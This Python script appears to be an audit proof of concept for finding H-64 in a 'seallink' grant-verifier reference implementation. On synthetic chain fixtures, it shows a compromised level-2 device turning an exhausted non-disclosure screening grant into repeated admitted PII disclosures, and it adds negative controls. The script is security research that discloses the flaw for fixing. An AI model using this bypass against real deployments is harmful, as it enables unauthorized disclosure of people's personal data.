#!/usr/bin/env python3
"""
PoC for H-64 (Class I — Confirmed Spec + Impl Exploit, HIGH):
SPEC-07 §3 Phase-2 Dual-Control Escalation via Non-Disclosure / Phase-1 Screening Grant Reuse
& Exhausted-Quota Bypass.

Demonstrates on unmodified commit bff37882 (strict Draft 2020-12 jsonschema enabled):
  1. Holder's link.grant issues a non-disclosure grant (`agent/brief`: external_mutation=false,
     discloses_data=false in registry/actions.json) with a single-call term quota (`max = "1"`).
  2. Phase 1 (`screening`) consumes the single quota unit (ADMIT) and refuses the 2nd screening
     call (`QUOTA_EXCEEDED`), proving the grant is a non-disclosure Phase-1 screening grant whose
     quota is 100% exhausted.
  3. A compromised L2 device (which cannot sign `seallink-grant/1`) signs fresh
     `approve-pii-disclosure` owner commands referencing that exact exhausted `agent/brief` grant
     and invokes `verify_federation_disclosure(phase="pii_disclosure")` REPEATEDLY:
     -> BOTH calls ADMIT (`verdict == "ADMIT"`), exfiltrating arbitrary `policy.disclosure_fields`
     PII without `link.grant` ever authorizing `discloses_data == true` and completely bypassing
     the exhausted `max = "1"` term quota.
  4. Negative controls:
     - A grant with `external_mutation = true` (`mail/send`) is refused `FEDERATION_POLICY_DENIED`.
     - A Phase-2 call with mismatched `fields_sha256` is refused `FEDERATION_POLICY_DENIED`.
"""
from __future__ import annotations

import copy
import json
import sys
from pathlib import Path
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be available"

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc-h64:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h64:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS_MAIN,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any]) -> None:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=748000, update_height=749000)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> int:
    # Confirm registry/actions.json classifies agent/brief as discloses_data=False, external_mutation=False
    actions_reg = json.loads((Path(__file__).resolve().parents[3] / "registry" / "actions.json").read_text(encoding="utf-8"))
    brief_meta = next(a for a in actions_reg["actions"] if a["action"] == "agent/brief")
    assert brief_meta["external_mutation"] is False and brief_meta["discloses_data"] is False, brief_meta

    ch = _make_chain()
    now = ch["now"]
    k_holder_o, k_holder_g = _kp("holder-o"), _kp("holder-g")
    k_peer_o, k_peer_g = _kp("peer-o"), _kp("peer-g")
    k_exec = _kp("exec-key")
    k_dev = _kp("l2-dev")

    holder_reg = {"txid": _h32("holder-reg"), "vout": 0}
    peer_reg = {"txid": _h32("peer-reg"), "vout": 0}
    tr_pin = {"name": "id/alice", "owner_policy": k_holder_o["owner_pol"], "registration": holder_reg}
    peer_pin = {"mode": "name", "name": "id/peer", "owner_policy": k_peer_o["owner_pol"], "registration": peer_reg}

    # Device entry (ceiling=2, bip340) pinned in Alice's manifest
    dev_seal_tx = _h32("dev-seal-tx")
    _add_tx(ch, dev_seal_tx, 749000, {"0": {"script_pubkey_hex": k_holder_o["p2wpkh_spk"], "value_sat": 546}})
    dev_entry = {
        "ceiling": 2,
        "key": k_dev["xonly"],
        "label": "compromised-l2-laptop",
        "network": "main",
        "owner": "id/alice",
        "presence": "declared",
        "salt": _h32("dev-salt"),
        "seal": {"script_policy": k_holder_o["owner_pol"], "txid": dev_seal_tx, "vout": 0},
        "type": "seallink-device-entry/1",
    }
    de_root, de_pfs = sl.build_salted_set_merkle([dev_entry], depth=16, mask_seed=b"\x44" * 32)
    de_head = {"merkle_root": de_root, "network": "main", "owner": "id/alice", "seq": 1, "set_kind": "devices", "type": "seallink-set-head/1"}
    dev_proof = {"entry": dev_entry, "head": de_head, "proof": de_pfs[sl.signing_digest(dev_entry).hex()]}
    holder_man = {
        "network": "main",
        "owner": "id/alice",
        "seq": 1,
        "sets": {"devices": {"seq": 1, "sha256": sl.content_addr(de_head)}},
        "type": "seallink-manifest/1",
    }
    _add_name(ch, "id/alice", holder_reg, k_holder_o["owner_pol"], {"link": {"grant": k_holder_g["xonly"]}, "m": {"h": sl.content_addr(holder_man), "s": 1}})
    _add_name(ch, "id/peer", peer_reg, k_peer_o["owner_pol"], {"link": {"grant": k_peer_g["xonly"]}})

    # Helper to mint a revocable grant + 0x01 issuance anchor
    def _mint_grant(tag: str, action: str, target: str, max_calls: str = "1") -> tuple[dict[str, Any], str, str]:
        f_tx, s_tx, i_tx = _h32(f"{tag}-f"), _h32(f"{tag}-s"), _h32(f"{tag}-i")
        _add_tx(ch, f_tx, 749980, {"0": {"script_pubkey_hex": k_holder_o["p2wpkh_spk"], "spent_by_txid": s_tx, "value_sat": 2000}})
        _add_tx(
            ch, s_tx, 749991,
            {"0": {"script_pubkey_hex": k_peer_g["p2wpkh_spk"], "value_sat": 1000}, "1": {"script_pubkey_hex": k_holder_o["p2wpkh_spk"], "spent_by_txid": i_tx, "value_sat": 1000}},
            inputs=[_w_input(ch, f_tx, 0, k_holder_o)],
        )
        gp = {
            "capabilities": [{
                "action": action,
                "quotas": [{"kind": "seallink/count", "max": max_calls, "resource": target, "unit": "calls", "window": "term"}],
                "target": target,
            }],
            "executor": {"key": k_exec["xonly"], "name": "id/vault"},
            "genesis": GENESIS_MAIN,
            "issuer": {**tr_pin, "role_policy": {"m": 1, "pks": [k_holder_g["xonly"]]}},
            "min_depth": 1,
            "network": "main",
            "not_after_height": 755000,
            "not_before_height": 749990,
            "recent_block": _bh(749990),
            "recipient": peer_pin,
            "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": k_peer_g["owner_pol"], "txid": s_tx, "vout": 0}},
            "type": "seallink-grant/1",
        }
        g_env = sl.sign_envelope(gp, [k_holder_g["sk"]])
        gid = sl.object_id(gp)
        _add_tx(
            ch, i_tx, 749992, {},
            inputs=[_w_input(ch, s_tx, 1, k_holder_o)],
            opreturn_hex=sl.encode_opreturn(
                0x01,
                sl.signing_digest({"genesis": GENESIS_MAIN, "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}).hex(),
            ).hex(),
        )
        return g_env, gid, i_tx

    # Mint non-disclosure grant (agent/brief: discloses_data=False, external_mutation=False, quota max="1")
    brief_grant, brief_gid, brief_itx = _mint_grant("brief", "agent/brief", "agent:id/alice:screen", max_calls="1")
    # Mint external_mutation=True grant (mail/send) for negative control
    send_grant, send_gid, send_itx = _mint_grant("send", "mail/send", "mailbox:id/alice:work", max_calls="5")

    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        require_jsonschema=True,
        enabled_modules={"core", "federated-screening"},
    )
    j = sv.FencedJournal(_h32("j-h64"), chain_scope=("main", GENESIS_MAIN), enabled_modules=verifier.enabled_modules)

    pii_fields = {"ssn": _h32("alice-ssn"), "dob": _h32("alice-dob")}
    fsha = sl.pii_disclosure_digest("id/alice", "id/peer", "id/vault", pii_fields)
    policy = {
        "disclosure_fields": pii_fields,
        "local_executor_key": k_exec["xonly"],
        "local_executor_name": "id/vault",
        "max_screening_cap": 1,
        "trust_root_pin": tr_pin,
        "trusted_peers": ["id/peer"],
    }

    # Step 1: Exhaust Phase-1 screening quota (1/1 ADMIT, 2nd call QUOTA_EXCEEDED)
    p1_ctx = {"issuance_txid": brief_itx, "peer_id": "id/peer", "phase": "screening"}
    r_p1_first = verifier.verify_federation_disclosure(policy, p1_ctx, brief_grant, _clean_ch(ch), journal=j)
    r_p1_second = verifier.verify_federation_disclosure(policy, p1_ctx, brief_grant, _clean_ch(ch), journal=j)
    assert r_p1_first.verdict == "ADMIT", f"Expected Phase-1 call 1 ADMIT, got {r_p1_first}"
    assert r_p1_second.verdict == "REFUSE" and r_p1_second.refusal_code == "QUOTA_EXCEEDED", f"Expected Phase-1 call 2 QUOTA_EXCEEDED, got {r_p1_second}"

    # Step 2 (POSITIVE EXPLOIT): Compromised L2 device escalates the EXACT SAME non-disclosure
    # (discloses_data=false) AND quota-exhausted Phase-1 grant into UNLIMITED Phase-2 PII disclosures!
    def _make_l2_approval(gid: str, nonce_lbl: str, fields_sha: str) -> dict[str, Any]:
        return sl.sign_envelope(
            {
                "arguments": {"fields_sha256": fields_sha, "grant_id": gid, "recipient_name": "id/peer", "route_mode": "direct"},
                "command": "approve-pii-disclosure",
                "exp": now + 300,
                "genesis": GENESIS_MAIN,
                "iat": now,
                "level": 2,
                "network": "main",
                "nonce": _h32(nonce_lbl),
                "owner": "id/alice",
                "target_executor": "id/vault",
                "type": "seallink-owner-command/1",
            },
            [k_dev["sk"]],
        )

    for attempt in (1, 2, 3):
        p2_ctx = {
            "approval_command": _make_l2_approval(brief_gid, f"exfil-nonce-{attempt}", fsha),
            "device_proof": dev_proof,
            "disclosure_fields": pii_fields,
            "fields_sha256": fsha,
            "issuance_txid": brief_itx,
            "manifests": {"id/alice": holder_man},
            "peer_id": "id/peer",
            "phase": "pii_disclosure",
            "route_hops": [{"actor": "id/peer", "role": "recipient"}],
        }
        r_p2 = verifier.verify_federation_disclosure(policy, p2_ctx, brief_grant, _clean_ch(ch), journal=j)
        assert r_p2.verdict == "ADMIT", f"Exploit failed on Phase-2 attempt {attempt}: {r_p2}"

    print(
        "[PASS] POSITIVE EXPLOIT (H-64): Exhausted non-disclosure agent/brief grant "
        "(discloses_data=false, Phase-1 2nd call -> QUOTA_EXCEEDED) was escalated by compromised L2 device "
        "into 3 consecutive ADMITTED Phase-2 PII disclosures!"
    )

    # Step 3 (NEGATIVE CONTROLS):
    # (a) external_mutation=True grant (mail/send) MUST be refused FEDERATION_POLICY_DENIED
    nc_ctx_mut = {
        "approval_command": _make_l2_approval(send_gid, "nc-mut-nonce", fsha),
        "device_proof": dev_proof,
        "disclosure_fields": pii_fields,
        "fields_sha256": fsha,
        "issuance_txid": send_itx,
        "manifests": {"id/alice": holder_man},
        "peer_id": "id/peer",
        "phase": "pii_disclosure",
        "route_hops": [{"actor": "id/peer", "role": "recipient"}],
    }
    r_nc_mut = verifier.verify_federation_disclosure(policy, nc_ctx_mut, send_grant, _clean_ch(ch), journal=j)
    assert r_nc_mut.verdict == "REFUSE" and r_nc_mut.refusal_code == "FEDERATION_POLICY_DENIED", r_nc_mut

    # (b) Mismatched fields_sha256 MUST be refused FEDERATION_POLICY_DENIED
    nc_ctx_sha = {
        "approval_command": _make_l2_approval(brief_gid, "nc-sha-nonce", _h32("wrong-fields-sha")),
        "device_proof": dev_proof,
        "disclosure_fields": pii_fields,
        "fields_sha256": fsha,
        "issuance_txid": brief_itx,
        "manifests": {"id/alice": holder_man},
        "peer_id": "id/peer",
        "phase": "pii_disclosure",
        "route_hops": [{"actor": "id/peer", "role": "recipient"}],
    }
    r_nc_sha = verifier.verify_federation_disclosure(policy, nc_ctx_sha, brief_grant, _clean_ch(ch), journal=j)
    assert r_nc_sha.verdict == "REFUSE" and r_nc_sha.refusal_code == "FEDERATION_POLICY_DENIED", r_nc_sha

    print(
        "[PASS] NEGATIVE CONTROL (H-64): external_mutation=true (mail/send) grant and mismatched "
        "fields_sha256 were both refused FEDERATION_POLICY_DENIED."
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
